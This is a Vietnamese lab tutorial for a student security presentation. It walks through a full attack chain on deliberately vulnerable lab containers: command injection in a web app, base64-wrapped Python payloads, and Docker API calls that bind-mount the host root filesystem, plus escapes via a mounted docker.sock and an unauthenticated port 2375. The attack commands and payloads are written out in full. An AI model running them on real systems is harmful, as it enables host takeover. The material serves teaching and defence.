# Workstream 3 — Sockets & Docker API

> **Câu hỏi dành cho bạn khi thuyết trình:** *"Vì sao việc mount `docker.sock` hoặc mở cổng TCP 2375 có thể khiến người truy cập Docker API có ngay quyền tương đương root trên host?"*

Người thực hiện: ____________  ·  Container thực hành: `dsl-socket` (mount docker.sock), `dsl-api` (mở cổng 2375), `dsl-web` (RCE) · bản đã gia cố (hardened): `dslh-socket-proxy`  ·  Phần việc phụ trách: **chuỗi tấn công chính từ đầu đến cuối (primary chain)**

> **Lời nhắn trước khi bắt tay vào làm:** Bạn sẽ phụ trách phần mà cả nhóm có lẽ đang tò mò nhất. Làm sao một lỗi thường gặp trong ứng dụng web lại có thể dẫn đến việc kẻ tấn công có quyền `root` trên máy chủ chạy Docker? Bạn đừng vội sao chép rồi chạy hết các lệnh một lượt nhé. Ở mỗi bước, hãy dừng lại vài giây tự đoán xem chuyện gì sắp xảy ra, chạy lệnh để tận mắt kiểm chứng, rồi mở mã nguồn để tìm hiểu vì sao kết quả lại như vậy. Hãy khoan mở phần **D. Đáp án tham khảo** ở cuối bài cho tới khi bạn tự tay thử nghiệm và thử giải thích lại từng bước cho một bạn cùng nhóm nghe. Cứ đi từng bước một, bạn sẽ thấy cơ chế này dễ hiểu hơn mình tưởng đấy!

---

## A. Bức tranh lớn — Vì sao truy cập được Docker API lại có thể dẫn đến toàn quyền trên máy chủ?

Trước khi gõ dòng lệnh đầu tiên, bạn chỉ cần hình dung mối quan hệ giữa Docker CLI và Docker daemon qua một ví dụ quen thuộc trong cuộc sống hằng ngày.

Hãy tưởng tượng Docker daemon (`dockerd`) là bác trưởng ca bảo vệ của một tòa nhà. Bác nắm chùm chìa khóa vạn năng (`root` trên host) và ngồi trực bên một chiếc bộ đàm nội bộ. Khi bạn gõ `docker run`, Docker CLI gửi yêu cầu tạo container cho daemon, giống như bạn dùng bộ đàm nhờ bác bảo vệ mở cửa giúp mình. Trên máy cục bộ, chiếc bộ đàm ấy chính là tệp Unix socket `/var/run/docker.sock`. Khi cấu hình quản lý từ xa qua mạng, người quản trị có thể mở cổng TCP **2375** (truyền dữ liệu ở dạng rõ, không yêu cầu xác thực) hoặc **2376** (có TLS). Điểm cần nhớ trong lab là **daemon chạy với quyền `root` và thực hiện các yêu cầu quản trị nhận được qua API.** Vì vậy, ai có toàn quyền gọi API qua chiếc bộ đàm này cũng có thể yêu cầu daemon thực hiện các thao tác với quyền `root` trên máy chủ.

Vậy những yêu cầu nào gửi tới API có thể khiến tác động vượt ra ngoài phạm vi container và ảnh hưởng đến máy chủ? Trong tình huống này, bạn không cần đến lỗi tràn bộ nhớ hay mã khai thác ("exploit") đặc biệt nào. API vẫn hoạt động *đúng như thiết kế*. Qua một yêu cầu `POST /containers/create`, bạn yêu cầu daemon tạo một container mới và **bind-mount toàn bộ thư mục gốc `/` của máy thật vào bên trong container đó** rồi chạy lệnh (hoặc bật `--privileged`, hoặc gắn `--pid=host` kết hợp `nsenter`). Chẳng hạn, chỉ một đoạn JSON ngắn như `{"Image":"ubuntu","Cmd":["chroot","/host","sh","-c","…"],"HostConfig":{"Binds":["/:/host"]}}` đã đủ để container mới truy cập được toàn bộ hệ thống tệp của máy chủ.

Trong thực tế, **mount `docker.sock` vào container là một trong những cách cấu hình dễ gây hiểu lầm nhất**. Bạn có thể bắt gặp cách cấu hình này ở các hệ thống CI runner (build image tự động), các cách triển khai nhanh "Docker-in-Docker", hay các agent giám sát container. Một khi container đó có lỗi thực thi lệnh từ xa (RCE), kẻ tấn công có thể lập tức giành quyền `root` trên host. Nhiều người tìm cách hạn chế rủi ro bằng cách gắn thêm cờ `:ro` vào mount socket vì nghĩ "chỉ cho đọc thì sợ gì". Ở đây, `:ro` chỉ đặt *bản thân tệp socket* ở chế độ chỉ đọc trên hệ thống tệp, chứ **không hề** buộc *API ở đầu bên kia của kết nối* chỉ tiếp nhận yêu cầu đọc. Bạn cứ hình dung chiếc bộ đàm được gắn chặt vào tường để không ai tháo đi được. Nút nói vẫn hoạt động, nên người dùng vẫn có thể gửi yêu cầu `POST` làm thay đổi trạng thái hệ thống, chẳng hạn như yêu cầu tạo container mới.

**Khi cổng TCP 2375 được mở mà không có xác thực, rủi ro tương tự cũng xuất hiện trên mạng.** Tình huống này thường xảy ra khi ai đó bật tính năng quản lý từ xa cho tiện hoặc dùng cờ `-H tcp://0.0.0.0:2375`. Các đợt quét Internet công khai (trên Shodan hay Censys) đến nay vẫn ghi nhận hàng nghìn cổng `2375` có thể truy cập từ Internet. *(Lưu ý nguyên tắc đạo đức của nhóm: trong báo cáo, nhóm chỉ trích dẫn **con số thống kê công khai** đó để dẫn chứng thực tế, tuyệt đối **không** tự ý quét bất kỳ hệ thống nào ngoài lab!)*

Đến đây, bạn có thể thấy **vì sao phần của mình giúp kết nối các nội dung trong bài thuyết trình của nhóm**. Nếu bạn chỉ nói *"giả sử admin lỡ tay chạy web server với `--privileged`"*, người nghe có thể thắc mắc liệu tình huống ít gặp này có thực tế không. Chuỗi tấn công bạn phụ trách đưa ra một ví dụ thuyết phục hơn: *một ứng dụng web thông thường có lỗi command-injection và container chạy ứng dụng ấy lại truy cập được Docker API. Khi đó, chỉ một lỗi trong mã nguồn web cũng có thể dẫn đến việc mất quyền kiểm soát máy chủ, dù quản trị viên không mắc thêm lỗi cấu hình nào ở bước thoát container.*

Cũng chính vì thế, **chỉ mount socket ở chế độ read-only sẽ không giải quyết được vấn đề**. Nguyên tắc đầu tiên là **đừng mount socket** vào container. Nếu một thành phần bắt buộc phải gọi Docker API để hoạt động, hãy đặt một **proxy lọc yêu cầu** phía trước API (dùng allow-list để chỉ cho phép những lệnh thực sự cần thiết), đồng thời **cô lập mạng** để các container không đáng tin cậy không thể kết nối tới proxy. Cả hai lớp phòng thủ này bạn sẽ được tận mắt kiểm chứng ở Workstream 4.

Trước khi vào thực hành, bạn có thể dành ít phút làm quen với các tệp sẽ dùng trong repo: `attacks/04-socket-pivot/escape-docker-sock.sh`, `escape-tcp-2375.sh`, script chính `attacks/02-container-rce/chain-via-rce.sh`, và xem qua mã nguồn ứng dụng web được cố ý giữ lại lỗi để thực hành ở `lab/targets/vuln-app/app.py` (lỗ hổng command-injection nằm ngay tại route `/ping`).

---

## B. Làm từng bước — tự tay dựng cả chuỗi tấn công (full kill-chain)

> **Chuẩn bị:** mở terminal trên VM lab, `cd ~/Final_pentest`, rồi bật môi trường có lỗ hổng:
> `( cd lab/compose && docker compose -f vulnerable.yml up -d )`
>
> Nguyên tắc xuyên suốt phần này: **đừng chạy script vội.** Ở mỗi bước, bạn tự gõ từng lệnh, tự đoán kết quả trước khi Enter, đọc kết quả, rồi mới hiểu cơ chế. Script có sẵn chỉ được dùng ở cuối để *đối chiếu*, chứ không phải để làm thay bạn. Cả chuỗi dưới đây mô phỏng đúng việc một pentester thật sẽ làm: từ một lỗ hổng web nhỏ, dò đường, tự dựng công cụ, rồi leo tới quyền root trên máy chủ.

### Giai đoạn 1 — Chiếm được chỗ đứng đầu tiên (foothold)

#### Bước 1 — Xác nhận lỗ hổng RCE trong ứng dụng web

Trang web chạy ở cổng `8080`, nhận tham số người dùng rồi gọi `ping <host>` dưới hệ điều hành. Trước khi gõ, bạn thử đoán: nếu ứng dụng ghép thẳng chuỗi bạn nhập vào `ping <host>`, thì khi gửi `host=127.0.0.1; id`, shell sẽ hiểu đó là **một** lệnh hay **hai** lệnh? Và lệnh `id` sẽ chạy với quyền ai?

```bash
curl -s --get http://localhost:8080/ping --data-urlencode 'host=127.0.0.1'      ; echo
curl -s --get http://localhost:8080/ping --data-urlencode 'host=127.0.0.1; id'  ; echo
```

Nhìn ngay sau phần kết quả ping ở lần gọi thứ hai: đầu ra của `id` có `uid=0(root)` không? Đó là dấu hiệu bạn vừa thực thi mã từ xa (RCE) với quyền `root` *bên trong container*. Lý do chỉ một dấu `;` làm đổi mọi thứ: ứng dụng đem chuỗi người dùng ghép vào một câu lệnh văn bản rồi giao cho shell (qua `shell=True`/`os.system`). Với shell, `;` — cũng như `|`, `&&`, `$(...)`, backtick — là **ký tự đặc biệt** dùng để tách/ghép lệnh. Dữ liệu người dùng bị shell *diễn giải như mã điều khiển* thay vì được truyền vào `ping` như một *đối số dữ liệu thuần*.

#### Bước 2 — Tự tạo "công cụ tấn công" của riêng bạn

Gõ lại `curl ... --data-urlencode` cho mỗi lệnh thì rất mỏi tay. Pentester luôn tự dựng một công cụ nhỏ để tái sử dụng. Bạn tạo một hàm shell gói sẵn lỗ hổng injection — từ giờ `rce '<lệnh>'` nghĩa là "chạy `<lệnh>` bên trong container web":

```bash
rce(){ curl -s --get http://localhost:8080/ping --data-urlencode "host=127.0.0.1; $1" | sed -e 's/<[^>]*>//g'; }
rce 'id'
rce 'uname -a'
rce 'cat /etc/os-release | head -3'
```

Từ đây, mỗi lần bạn gọi `rce`, bạn đang nói chuyện trực tiếp với container nạn nhân. Hãy giữ hàm này trong suốt bài.

#### Bước 3 — Trinh sát từ bên trong: "mình đang đứng ở đâu?"

Trước khi leo thang, pentester luôn tự hỏi container này có đặc quyền gì bất thường không. Bạn hãy **đoán trước**: liệu container web `dsl-web` có chạy `--privileged`, hay có được mount sẵn `docker.sock` không? (Nếu chưa chắc, mở lại `lab/compose/vulnerable.yml` xem service `web`.)

```bash
rce 'cat /proc/self/status | grep -i capeff'     # bộ capability đang có
rce 'ls -la /var/run/docker.sock 2>&1'           # có socket không?
rce 'cat /proc/1/cgroup | head -2'               # có dấu hiệu privileged?
```

Bạn sẽ thấy: `dsl-web` **không** có `docker.sock` (lệnh báo không tồn tại), **không** privileged, capability ở mức mặc định. Nói cách khác, nhìn bề ngoài container này *có vẻ được cách ly tử tế*. Đây chính là điểm mấu chốt khiến chuỗi tấn công này thuyết phục: ta sắp thoát ra host **mà không cần** admin cấu hình sai gì thêm trên chính container bị RCE.

### Giai đoạn 2 — Tìm đường pivot

#### Bước 4 — Container này với tới được dịch vụ nào trên mạng nội bộ?

Isolation bề ngoài có vẻ ổn, nhưng còn *mạng* thì sao? Docker đặt mọi service trong stack vào cùng một mạng `dsl-labnet`. Bạn hãy đoán: từ `dsl-web`, liệu có gọi thẳng được tới Docker API đang lắng nghe ở `api-exposed:2375` không?

```bash
rce 'python3 -c "import socket; socket.create_connection((\"api-exposed\",2375),3); print(\"API_REACHABLE\")" 2>&1'
```

Nếu in ra `API_REACHABLE`, bạn vừa tìm thấy đường pivot: dù cổng `2375` không hề lộ ra ngoài VM, container web vẫn **gọi trực tiếp được Docker API qua mạng nội bộ, không cần mật khẩu**. Đây là điều kiện thứ hai (bên cạnh RCE) để cả chuỗi chạy được.

### Giai đoạn 3 — Tự tay điều khiển Docker API (không dùng script)

Giờ đến phần cốt lõi. Thay vì chạy một script lo hết, bạn sẽ **tự gõ từng lời gọi API** để thật sự hiểu từng mảnh ghép. Vì các lời gọi API phải đi *xuyên qua* lỗ hổng injection (mà dấu nháy, xuống dòng dễ làm vỡ cú pháp shell), pentester dùng một mẹo kinh điển: **viết payload Python, mã hóa base64, rồi mới tiêm vào** — phía trong container tự `base64 -d | python3` để chạy. Bạn tạo thêm một hàm tiện ích:

```bash
apirce(){ b=$(printf '%s' "$1" | base64 | tr -d '\n'); rce "echo $b | base64 -d | python3"; }
```

#### Bước 5 — Fingerprint API: nó là ai, đang chạy gì?

```bash
apirce 'import urllib.request as u; print(u.urlopen("http://api-exposed:2375/version").read().decode())'
apirce 'import urllib.request as u; print(u.urlopen("http://api-exposed:2375/containers/json").read().decode())'
```

`/version` xác nhận đúng là một Docker daemon (có `ApiVersion`), còn `/containers/json` liệt kê các container nó đang quản lý. Bạn vừa chứng minh: từ trong một web app bị RCE, ta đã "cầm được bộ đàm" gọi thẳng daemon root của host.

#### Bước 6 — Tự dựng container độc hại: mount cả `/` của host vào

Đây là đòn quyết định. Bạn yêu cầu daemon tạo một container mới mà **bind-mount toàn bộ thư mục gốc `/` của máy chủ** vào `/host` (để an toàn, gắn `:ro` — chỉ đọc). Trước khi chạy, hãy đoán: trường JSON nào là thứ biến "gọi được API" thành "đọc được file host"?

```bash
apirce '''
import urllib.request as u, json
api="http://api-exposed:2375"
spec={"Image":"ubuntu:22.04","Tty":True,
      "Cmd":["/bin/sh","-c","cat /host/root/HOST_PROOF.txt 2>/dev/null"],
      "HostConfig":{"Binds":["/:/host:ro"]}}
cid=json.load(u.urlopen(u.Request(api+"/containers/create?name=labpwn",
     json.dumps(spec).encode(),{"Content-Type":"application/json"})))["Id"]
print("created:", cid[:12])
'''
```

Câu trả lời: **`HostConfig.Binds`** (hai anh em nguy hiểm cùng họ là `Privileged` và `PidMode`). Chính nó bảo daemon root gắn ổ đĩa host vào container mới. API không cần CVE nào cả — nó hoạt động *đúng thiết kế*; vấn đề là một bên không có quyền quản trị lại gọi được API.

#### Bước 7 — Khởi chạy, chờ, và đọc bằng chứng trên host

```bash
apirce '''
import urllib.request as u
api="http://api-exposed:2375"; c=api+"/containers/labpwn"   # tham chiếu theo TÊN cho chắc
u.urlopen(u.Request(c+"/start",b""))
u.urlopen(u.Request(c+"/wait",b""))
print(u.urlopen(c+"/logs?stdout=1&stderr=1").read().decode(errors="replace"))
'''
```

Nếu màn hình in ra chuỗi `DOCKER-SEC-LAB host proof`, xin chúc mừng: bạn vừa đọc được file nằm trong thư mục `root` của **máy chủ thật**, chỉ khởi đầu từ một đường dẫn web ở cổng 8080. Đó là toàn bộ sức nặng của chuỗi tấn công.

<figure class="diagram">
<svg viewBox="0 0 900 230" role="img" aria-label="Sơ đồ chuỗi tấn công chính: một lỗi command-injection trong ứng dụng web ở cổng 8080 cho phép gọi Docker API 2375 không xác thực qua mạng nội bộ; request POST tạo container mới với Binds gắn toàn bộ ổ đĩa host vào, từ đó đọc được file của máy chủ và chiếm quyền root trên host." xmlns="http://www.w3.org/2000/svg" style="max-width:100%;height:auto;font-family:inherit">
  <defs>
    <marker id="c_ah" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path d="M0 0 L10 5 L0 10 z" fill="currentColor"/></marker>
    <marker id="c_aha" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path d="M0 0 L10 5 L0 10 z" fill="#d97706"/></marker>
  </defs>
  <text x="16" y="34" font-size="12.5" font-weight="600" opacity="0.82">Chuỗi tấn công chính: chỉ một lỗi web → toàn quyền máy chủ</text>
  <!-- N1 web -->
  <rect x="16" y="70" width="176" height="70" rx="8" fill="none" stroke="currentColor" stroke-width="1.5"/>
  <text x="104" y="98" text-anchor="middle" font-size="12">Ứng dụng web :8080</text>
  <text x="104" y="116" text-anchor="middle" font-size="10.5" opacity="0.75">command injection (RCE)</text>
  <text x="104" y="162" text-anchor="middle" font-size="10" opacity="0.7">tất cả những gì attacker có</text>
  <!-- N2 api -->
  <rect x="256" y="70" width="188" height="70" rx="8" fill="none" stroke="currentColor" stroke-width="1.5"/>
  <text x="350" y="98" text-anchor="middle" font-size="12">Docker API :2375</text>
  <text x="350" y="116" text-anchor="middle" font-size="10.5" opacity="0.75">daemon = root host · không auth</text>
  <!-- N3 new container -->
  <rect x="508" y="70" width="176" height="70" rx="8" fill="none" stroke="#d97706" stroke-width="1.8"/>
  <text x="596" y="98" text-anchor="middle" font-size="12">Container mới</text>
  <text x="596" y="116" text-anchor="middle" font-size="10.5" fill="#d97706">HostConfig.Binds "/:/host"</text>
  <!-- N4 host -->
  <rect x="748" y="70" width="140" height="70" rx="8" fill="none" stroke="#16a34a" stroke-width="1.8"/>
  <text x="818" y="98" text-anchor="middle" font-size="12" fill="#16a34a">Ổ đĩa host /</text>
  <text x="818" y="116" text-anchor="middle" font-size="10.5" fill="#16a34a">✓ root trên host</text>
  <!-- arrows -->
  <path d="M192 105 L256 105" fill="none" stroke="currentColor" stroke-width="1.5" marker-end="url(#c_ah)"/>
  <text x="224" y="97" text-anchor="middle" font-size="9.5" opacity="0.7">mạng nội bộ</text>
  <path d="M444 105 L508 105" fill="none" stroke="currentColor" stroke-width="1.5" marker-end="url(#c_ah)"/>
  <text x="476" y="97" text-anchor="middle" font-size="9.5" opacity="0.7">POST create</text>
  <path d="M684 105 L748 105" fill="none" stroke="#d97706" stroke-width="2" marker-end="url(#c_aha)"/>
  <text x="716" y="97" text-anchor="middle" font-size="9.5" fill="#d97706">mount /</text>
</svg>
<figcaption><strong>Vì sao chuỗi này thuyết phục:</strong> admin không hề bật <code>--privileged</code> hay mount socket cho web. Chỉ cần ứng dụng web dính RCE <em>và</em> với tới được Docker API, kẻ tấn công nhờ chính daemon (chạy <code>root</code>) tạo một container gắn <code>/:/host</code> — rồi đọc sạch máy chủ. API không dính CVE nào; nó chạy <em>đúng thiết kế</em>.</figcaption>
</figure>

#### Bước 8 — Dọn dẹp sạch sẽ (một PoC chuyên nghiệp không để lại rác)

```bash
apirce '''
import urllib.request as u
api="http://api-exposed:2375"
u.urlopen(u.Request(api+"/containers/labpwn?force=1&v=1",method="DELETE"))
print("cleaned: labpwn")
'''
```

Vì sao cần `?force=1`? Nếu gọi `DELETE` trơn khi container chưa dừng hẳn, API trả lỗi **HTTP 409 Conflict**. Tham số `force=1&v=1` buộc gỡ cả container lẫn volume tạm. Chi tiết nhỏ này phân biệt một PoC cẩu thả với một PoC đáng tin: bạn chứng minh được tác động nhưng trả môi trường về sạch.

#### Bước 9 — Đối chiếu với script all-in-one

Bạn vừa tự tay làm xong đúng những gì script đóng gói. Giờ chạy bản tự động để đối chiếu, rồi **mở mã nguồn đọc lại**:

```bash
bash attacks/02-container-rce/chain-via-rce.sh http://localhost:8080 api-exposed 2375
sed -n '24,52p' attacks/02-container-rce/chain-via-rce.sh   # đoạn dựng payload + gọi API
```

Hãy tìm trong script: payload JSON được dựng ở đâu, vì sao tác giả cũng base64 payload trước khi tiêm, và dòng `DELETE …?force=1&v=1` đóng vai trò gì. Mọi thứ giờ sẽ quen thuộc vì chính bạn vừa gõ tay từng mảnh.

### Giai đoạn 4 — Hai con đường độc lập khác (cũng tự gõ)

#### Bước 10 — Escape qua `docker.sock` được mount (và huyền thoại `:ro`)

Rất thường gặp trong CI/CD: container được mount thẳng `docker.sock`, và người vận hành gắn thêm `:ro` tưởng là an toàn. Container `dsl-socket` (image `docker:27-cli`, có sẵn docker CLI) mô phỏng đúng tình huống đó. Bạn vào trong nó và tự gọi API qua Unix socket:

```bash
docker exec -it dsl-socket sh
# --- giờ bạn đang ở BÊN TRONG dsl-socket ---
ls -la /var/run/docker.sock                       # nó là socket, không phải file dữ liệu
docker -H unix:///var/run/docker.sock version      # nói chuyện được với daemon host
docker -H unix:///var/run/docker.sock run --rm -v /:/host:ro ubuntu:22.04 \
       sh -c 'cat /host/root/HOST_PROOF.txt; chroot /host id'
exit
```

Thấy `DOCKER-SEC-LAB host proof` chứ? `:ro` **không** ngăn được. Vì `docker.sock` không phải file dữ liệu tĩnh mà là *endpoint của một API*: cờ `:ro` chỉ khóa thao tác ghi/xóa lên *chính inode của file socket*, chứ không hề giới hạn các *yêu cầu* mà daemon ở đầu bên kia tiếp nhận. Nhớ lại hình ảnh ở phần A: `:ro` giống như lấy keo dán chặt hộp bộ đàm lên tường để không ai tháo trộm được cái hộp, nhưng nút bấm micro thì vẫn mở cho bất kỳ ai nhấn vào ra lệnh. Yêu cầu `POST` tạo container vì thế vẫn chạy như thường. Muốn thấy đúng lời gọi API trần, chạy script biến thể curl và đọc nó:

```bash
docker cp attacks/04-socket-pivot/escape-docker-sock.sh dsl-socket:/tmp/e.sh
docker exec dsl-socket sh /tmp/e.sh
sed -n '26,34p' attacks/04-socket-pivot/escape-docker-sock.sh   # curl --unix-socket gọi /containers/create
```

#### Bước 11 — Escape qua cổng TCP 2375 mở (có cần xác thực không?)

Con đường thứ ba: ai đó mở cổng quản trị `tcp://…:2375`. Lần này kẻ tấn công không cần đi vòng qua web app — gọi thẳng API qua mạng. Bạn thử từ máy tấn công (`dsl-attacker`) hoặc ngay trên VM. Trước khi chạy, đoán xem: để ra lệnh qua `:2375`, có cần username/password/token nào không?

```bash
docker compose -f lab/compose/vulnerable.yml --profile attacker up -d    # bật máy tấn công
docker exec -it dsl-attacker sh -c 'command -v curl >/dev/null || (apt-get update -qq && apt-get install -y -qq curl); sh'
# --- bên trong dsl-attacker ---
curl -s http://api-exposed:2375/version                                   # không cần đăng nhập!
curl -s -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:22.04","Cmd":["/bin/sh","-c","cat /host/root/HOST_PROOF.txt"],"HostConfig":{"Binds":["/:/host:ro"]}}' \
  http://api-exposed:2375/containers/create
exit
```

Điều đáng sợ nằm ở những gì bạn **không** phải gõ: không đăng nhập, không header xác thực. Bất kỳ ai có đường mạng tới cổng này đều toàn quyền điều khiển daemon — đây chính là lý do các con số Shodan/Censys về cổng 2375 lộ ra Internet lại đáng báo động (nhóm chỉ *trích dẫn thống kê công khai*, tuyệt đối không tự quét). Chạy bản script đầy đủ để xem toàn bộ luồng:

```bash
bash attacks/04-socket-pivot/escape-tcp-2375.sh api-exposed 2375
```

### Giai đoạn 5 — Thử phá chuỗi (bắc cầu sang phòng thủ)

#### Bước 12 — Đổi một biến: chặn đường mạng thì sao?

Bạn đã thấy cả 3 đường đều dựa trên "với tới được API". Thử cố tình trỏ chuỗi chính tới một đích **không** kết nối được:

```bash
bash attacks/02-container-rce/chain-via-rce.sh http://localhost:8080 api-exposed 9999
```

Toàn bộ chuỗi dừng ngay ở bước kiểm tra reachability (kết quả `NOT_APPLICABLE`). Hãy ghi nhớ quan sát nhỏ này: nó chính là lý do việc **tách mạng** (network segmentation) ở Workstream 4 có thể cắt đứt cả chuỗi — và là cầu nối tự nhiên để bạn bàn giao sang mảng phòng thủ.

> **Tự kiểm trước khi qua phần sau:** thử kể lại cho một bạn cùng nhóm (hoặc tự nói thành lời) 3 ý: *hai điều kiện nào phải đồng thời có để chuỗi chính chạy · trường API cụ thể nào biến "gọi được API" thành "đọc được file host" · vì sao hạ quyền non-root hay gắn `:ro` đều KHÔNG cứu được ở kịch bản này*. Nói trôi chảy là bạn đã làm chủ phần cốt lõi.

---

## ⚠️ Bẫy thường gặp

Khi tự tay làm lab hoặc chuẩn bị câu hỏi phản biện trên lớp, rất nhiều bạn hay vấp phải mấy ngộ nhận dưới đây — bạn lưu ý trước để khỏi mất thời gian gỡ rối nhé:

- **"Em đã mount `:ro` rồi nên chắc chắn an toàn"** — Như bạn vừa tận mắt chứng kiến ở Bước 3, đây là hiểu lầm phổ biến nhất của mảng này. Tệp socket được bảo vệ khỏi thao tác xóa hoặc ghi đè, nhưng API vẫn cho phép gửi yêu cầu thay đổi trạng thái và tạo container.
- **Tưởng rằng phải có CVE để "exploit" Docker daemon** — Hoàn toàn không. Các thao tác với Docker daemon trong bài đều *lạm dụng tính năng có sẵn* và không phụ thuộc vào lỗi phần mềm của daemon. Vì các tính năng này hoạt động đúng thiết kế nên bạn không thể trông chờ một bản vá (patch) từ Docker tự động giải quyết vấn đề cấu hình.
- **Thấy bước kiểm tra kết nối (reachability) thất bại rồi vội kết luận daemon đã an toàn** — Chưa chắc đâu! Khi kịch bản dừng ở bước kiểm tra kết nối, nguyên nhân thường chỉ là container web **không có đường mạng (route) tới** cổng API mà thôi. Hãy kiểm tra cấu hình mạng Docker trước khi đưa ra kết luận.
- **Gặp lỗi 404 `"no such image"` khi gọi `POST /containers/create`** — Khác với lệnh `docker run` quen thuộc trên terminal (thấy thiếu image sẽ tự động tải về giúp bạn), gọi thẳng API `POST /containers/create` đòi hỏi image trong payload phải nằm sẵn trên máy chủ, nếu thiếu image thì API sẽ trả về lỗi 404. Khi thử nghiệm trong lab, bạn nhớ pull trước hoặc chọn những image đã có sẵn như `ubuntu` hay `alpine`.
- **Nghĩ rằng chỉ cần chạy container bằng người dùng `non-root` là đủ an toàn** — Ở Workstream 2 (escape qua đĩa và capability), hạ quyền xuống `non-root` ngăn được nhiều cách khai thác. Nhưng trong kịch bản này, chỉ hạ quyền thì **vẫn chưa đủ**. Tiến trình trong container của bạn chỉ gửi yêu cầu qua API. Thành phần trực tiếp gắn ổ đĩa và đọc/ghi tệp trên máy chủ là *Docker daemon đang chạy với quyền root* trên host.
- **Trình bày cả 3 kịch bản như thể chúng là một cách khai thác duy nhất** — Khi làm slide, bạn hãy phân biệt rõ các giả định ban đầu. Đường Web RCE → API `2375`, đường mount `docker.sock`, và đường `--privileged` là 3 *điều kiện cấu hình sai hoàn toàn riêng biệt*. Hãy trình bày rành mạch từng kịch bản với điều kiện đi kèm của nó — nhờ vậy, người nghe có thể đánh giá mức độ tin cậy của từng kết quả.

---

## C. Câu hỏi suy ngẫm (trả lời bằng lời của mình)

Trước khi kéo xuống xem đáp án, bạn hãy thử tự diễn đạt câu trả lời cho 6 câu hỏi dưới đây bằng chính ngôn từ tự nhiên của mình — coi như đang tập dượt trả lời giảng viên trên bục thuyết trình:

1. Hãy lần lượt giải thích từng bước. Hai lời gọi `POST /containers/create` + `/start` đã biến quyền "truy cập được API" thành quyền đọc/ghi tệp tùy ý trên máy chủ như thế nào? Trường nào bên trong `HostConfig` có vai trò quyết định trong việc cấp quyền truy cập này?
2. Giải thích thật gãy gọn vì sao gắn `:ro` lên mount `docker.sock` chỉ là sự an toàn giả tạo? Cụ thể thì *cái gì* trở thành read-only, còn *cái gì* thì không?
3. Chuỗi tấn công chính của chúng ta chỉ xảy ra khi đồng thời có 2 điều kiện (ứng dụng web bị RCE **và** container kết nối được tới Docker API). Hãy nêu thử 2 bối cảnh kỹ thuật trong thực tế mà cả 2 điều kiện này dễ cùng xuất hiện (gợi ý: nghĩ về các hệ thống CI, mô hình sidecar container, hoặc các dịch vụ quản trị/metadata nội bộ).
4. Hãy so sánh 3 kịch bản của mảng này (Pillar 3) với kỹ thuật escape thẳng qua ổ đĩa ở Workstream 2 (Pillar 2) về phạm vi ảnh hưởng và mức độ "ồn ào". Theo bạn, cách nào để lại nhiều dấu hiệu hơn và do đó dễ bị hệ thống giám sát phát hiện hơn? *(Bạn sẽ được dùng Falco kiểm chứng ngay ở Workstream 4 đấy!)*
5. Biện pháp hạ quyền container xuống `non-root` (từng chặn được cách thoát container qua ổ đĩa ở WS2) lại **không chặn được kịch bản này**. Tại sao vậy? Và lớp kiểm soát bảo mật *nào* mới thực sự chặn đứng được nguy cơ này?
6. Ở bước dọn dẹp cuối cùng, script của chúng ta gọi `DELETE …?force=1`. Vì sao ở phiên bản đầu tiên, khi chưa có tham số này, API lại trả về lỗi HTTP `409`, và tại sao chi tiết dọn dẹp tưởng nhỏ nhặt ấy lại cực kỳ quan trọng đối với một bản PoC pentest *chuyên nghiệp, đáng tin cậy và không phá hoại môi trường*?

---

## 🎯 Thử thách tự giải (không có lời giải sẵn — chỉ gợi ý)

Nếu đã chạy mượt các bước trên và muốn thật sự làm chủ cơ chế API chứ không chỉ dừng ở việc bấm nút chạy script có sẵn, bạn hãy thử sức với hai bài toán nhỏ dưới đây nhé:

**Thử thách 1 — Từ ĐỌC sang GHI (kiểm chứng quyền ghi trên máy chủ).**
Ở bài lab chính, chúng ta mới dừng ở việc *đọc* tệp bằng chứng để giữ an toàn tuyệt đối. Giờ bạn hãy thử chỉnh sửa chuỗi tấn công để **ghi** một tệp đánh dấu hoàn toàn vô hại lên máy host (ví dụ `/tmp/OWNED_BY_<tên-bạn>`) thông qua API, sau đó kiểm tra trực tiếp trên máy host xem tệp đó có thực sự xuất hiện không. *(Lưu ý khi thực hành trong lab: chỉ tạo tệp đánh dấu trống để chứng minh — TUYỆT ĐỐI KHÔNG chèn backdoor, không chỉnh sửa `authorized_keys` hay cài cron job thật. Mục tiêu của pentester chuyên nghiệp là chứng minh được quyền ghi nhưng vẫn giữ môi trường lab ở trạng thái sạch sau khi kiểm thử.)*
- *Gợi ý:* Hãy nhìn vào chế độ gắn ổ đĩa trong `Binds` để đổi sang `rw`, đồng thời chỉnh `Cmd` thành câu lệnh tạo tệp đánh dấu; kiểm chứng xong nhớ xóa sạch tệp đó đi nhé.
- *Tự kiểm:* Xác nhận tệp đã xuất hiện trên host (bên ngoài mọi container), tự tay xóa nó đi, rồi viết ra đúng 1 câu giải thích vì sao nắm được quyền ghi tùy ý lên hệ thống tệp của host có thể làm mất tác dụng của mọi hàng rào bảo mật ("game over").

**Thử thách 2 — Biến thể `nsenter` (thử một cơ chế truy cập khác).**
Ở thử thách này, bạn hãy tìm cách đọc được tệp đánh dấu trên host qua Docker API nhưng **không dùng bind-mount ổ đĩa** nữa, mà chuyển sang kết hợp `--pid=host` + lệnh `nsenter` để bước thẳng vào namespace của tiến trình gốc PID 1 trên máy chủ.
- *Gợi ý:* Yêu cầu API tạo container với `HostConfig.PidMode="host"` đi kèm quyền hạn phù hợp, sau đó dùng `nsenter -t 1 -m -p` để thâm nhập vào mount namespace của host.
- *Tự kiểm:* Đọc thành công nội dung host marker, rồi viết 2 câu so sánh xem cơ chế hoạt động của cách này khác với bind-mount ở chỗ nào (và thử suy đoán xem vì sao Falco ở Workstream 4 có thể đưa ra hai loại cảnh báo khác nhau cho hai hành vi này).

---

## D. Đáp án tham khảo (mở sau khi đã làm B & C)

*Đo và kiểm chứng thực tế trên VM lab: Docker 29.10.2.*

- **Xác nhận RCE trên ứng dụng web.** Gọi `/ping?host=127.0.0.1; id` thực thi thành công lệnh chèn thêm với quyền **uid=0(root)** bên trong container `dsl-web`. *(Một chi tiết thú vị khi quan sát kỹ: lệnh ping ban đầu có thể báo `ping: not found` vì image tối giản của ứng dụng web không cài sẵn công cụ `ping`, nhưng lệnh được chèn sau dấu `;` vẫn chạy bình thường. Chi tiết này giúp bạn nhận ra bản chất của lỗ hổng RCE qua shell.)*
